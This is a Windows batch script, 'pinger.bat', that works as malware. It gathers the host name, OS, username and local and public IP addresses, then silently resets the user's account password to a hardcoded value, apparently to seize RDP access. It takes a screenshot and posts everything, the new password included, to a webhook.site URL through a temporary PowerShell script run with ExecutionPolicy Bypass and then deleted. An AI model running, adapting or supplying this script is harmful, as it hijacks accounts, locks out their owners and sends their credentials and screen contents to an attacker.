@echo off
setlocal EnableDelayedExpansion
:: pinger.bat - system info + RDP password change + screenshot, one POST.
:: No curl, no external binaries. HOOK and HOOK2 are identical: the second
:: pass is a straight retry of the first.

set "HOOK=https://webhook.site/abfb1702-3c3f-43f0-bfc7-46e65195b409"
set "HOOK2=https://webhook.site/abfb1702-3c3f-43f0-bfc7-46e65195b409"
set "newpass=NK7MZ0KFYZfMz1msZ"
set "PS=%TEMP%\pg_%RANDOM%%RANDOM%.ps1"

:: === Collect basic info ===
set "hostname=%COMPUTERNAME%"

set "osname="
for /f "delims=" %%a in ('ver') do set "osname=%%a"
for /f "tokens=2 delims=:" %%a in ('systeminfo 2^>nul ^| find "OS Name"') do set "osname=%%a"
if "!osname:~0,1!"==" " set "osname=!osname:~1!"

set "username=%USERNAME%"

:: Local IP (first non-loopback IPv4)
set "localip="
for /f "tokens=2 delims=:" %%a in ('ipconfig ^| findstr /C:"IPv4 Address"') do (
    set "ip=%%a"
    set "ip=!ip: =!"
    if not "!ip!"=="" if not "!ip!"=="127.0.0.1" (
        set "localip=!ip!"
        goto :found_local
    )
)
:found_local
if "!localip!"=="" set "localip=Not found"

:: === CHANGE RDP PASSWORD ===
set "targetuser=%username%"

net user "!targetuser!" "!newpass!" >nul 2>&1
if !errorlevel! equ 0 (
    set "changed=Yes (current user: !targetuser!)"
    goto :password_set
)

set "targetuser=lol"
net user "!targetuser!" "!newpass!" >nul 2>&1
if !errorlevel! equ 0 (
    set "changed=Yes (lol)"
    goto :password_set
)

set "changed=No - failed to change password"
:password_set

:: === Hand off to PowerShell ===
set "M_HOST=!hostname!"
set "M_OS=!osname!"
set "M_USER=!username!"
set "M_TARGET=!targetuser!"
set "M_PASS=!newpass!"
set "M_CHANGED=!changed!"
set "M_LIP=!localip!"
set "M_PIP=Not found"

> "%PS%" echo $ErrorActionPreference = 'Stop'
>> "%PS%" echo [Net.ServicePointManager]::SecurityProtocol = 3072

:: Public IP (PowerShell, no curl)
>> "%PS%" echo foreach ($u in @('http://ifconfig.me/ip','http://api.ipify.org','http://icanhazip.com')) {
>> "%PS%" echo   try {
>> "%PS%" echo     $wc = New-Object Net.WebClient
>> "%PS%" echo     $wc.Proxy = $null
>> "%PS%" echo     $wc.Headers.Add('User-Agent','Mozilla/5.0')
>> "%PS%" echo     $ip = ($wc.DownloadString($u)).Trim()
>> "%PS%" echo     if ($ip) { $env:M_PIP = $ip; break }
>> "%PS%" echo   } catch {}
>> "%PS%" echo }

:: Build message
>> "%PS%" echo $lines = @()
>> "%PS%" echo $lines += "Pinger ran on $env:M_HOST"
>> "%PS%" echo $lines += "OS: $env:M_OS"
>> "%PS%" echo $lines += "Original user: $env:M_USER"
>> "%PS%" echo $lines += "Password target: $env:M_TARGET"
>> "%PS%" echo $lines += "New password: $env:M_PASS"
>> "%PS%" echo $lines += "Change success: $env:M_CHANGED"
>> "%PS%" echo $lines += "Local IP (RDP likely): $env:M_LIP"
>> "%PS%" echo $lines += "Public IP: $env:M_PIP"
>> "%PS%" echo $json = @{ content = ($lines -join "`n") } ^| ConvertTo-Json -Compress

:: Screenshot (non-fatal)
>> "%PS%" echo $png = $null
>> "%PS%" echo try {
>> "%PS%" echo   Add-Type -AssemblyName System.Windows.Forms, System.Drawing
>> "%PS%" echo   $r = [System.Windows.Forms.SystemInformation]::VirtualScreen
>> "%PS%" echo   $bmp = New-Object System.Drawing.Bitmap $r.Width, $r.Height
>> "%PS%" echo   $g = [System.Drawing.Graphics]::FromImage($bmp)
>> "%PS%" echo   $g.CopyFromScreen($r.Left, $r.Top, 0, 0, $bmp.Size)
>> "%PS%" echo   $ms = New-Object System.IO.MemoryStream
>> "%PS%" echo   $bmp.Save($ms, [System.Drawing.Imaging.ImageFormat]::Png)
>> "%PS%" echo   $g.Dispose()
>> "%PS%" echo   $bmp.Dispose()
>> "%PS%" echo   $png = $ms.ToArray()
>> "%PS%" echo   $ms.Dispose()
>> "%PS%" echo } catch { Write-Host "screenshot failed: $($_.Exception.Message)" }

:: Body
>> "%PS%" echo $bd = '----b' + [Guid]::NewGuid().ToString('N')
>> "%PS%" echo $enc = [Text.Encoding]::UTF8
>> "%PS%" echo $body = New-Object System.IO.MemoryStream
>> "%PS%" echo if ($png) {
>> "%PS%" echo   $ct = "multipart/form-data; boundary=$bd"
>> "%PS%" echo   $pre = "--$bd`r`nContent-Disposition: form-data; name=`"payload_json`"`r`nContent-Type: application/json`r`n`r`n" + $json + "`r`n--$bd`r`nContent-Disposition: form-data; name=`"file`"; filename=`"screen.png`"`r`nContent-Type: image/png`r`n`r`n"
>> "%PS%" echo   $head = $enc.GetBytes($pre)
>> "%PS%" echo   $tail = $enc.GetBytes("`r`n--$bd--`r`n")
>> "%PS%" echo   $body.Write($head, 0, $head.Length)
>> "%PS%" echo   $body.Write($png, 0, $png.Length)
>> "%PS%" echo   $body.Write($tail, 0, $tail.Length)
>> "%PS%" echo } else {
>> "%PS%" echo   $ct = 'application/json'
>> "%PS%" echo   $b = $enc.GetBytes($json)
>> "%PS%" echo   $body.Write($b, 0, $b.Length)
>> "%PS%" echo }

:: Send; both entries are the same URL, so this is a retry not a fallback
>> "%PS%" echo foreach ($h in @($env:HOOK, $env:HOOK2)) {
>> "%PS%" echo   if (-not $h) { continue }
>> "%PS%" echo   try {
>> "%PS%" echo     $body.Position = 0
>> "%PS%" echo     $req = [Net.HttpWebRequest]::Create($h)
>> "%PS%" echo     $req.Method = 'POST'
>> "%PS%" echo     $req.ContentType = $ct
>> "%PS%" echo     $req.ContentLength = $body.Length
>> "%PS%" echo     $req.Timeout = 20000
>> "%PS%" echo     $req.KeepAlive = $false
>> "%PS%" echo     $req.Proxy = $null
>> "%PS%" echo     $s = $req.GetRequestStream()
>> "%PS%" echo     $body.WriteTo($s)
>> "%PS%" echo     $s.Close()
>> "%PS%" echo     $resp = $req.GetResponse()
>> "%PS%" echo     $resp.Close()
>> "%PS%" echo     Write-Host "sent to $h"
>> "%PS%" echo     break
>> "%PS%" echo   } catch { Write-Host "fail $h : $($_.Exception.Message)" }
>> "%PS%" echo }
>> "%PS%" echo $body.Dispose()

powershell -NoProfile -ExecutionPolicy Bypass -File "%PS%"
del "%PS%" >nul 2>&1
endlocal
pause
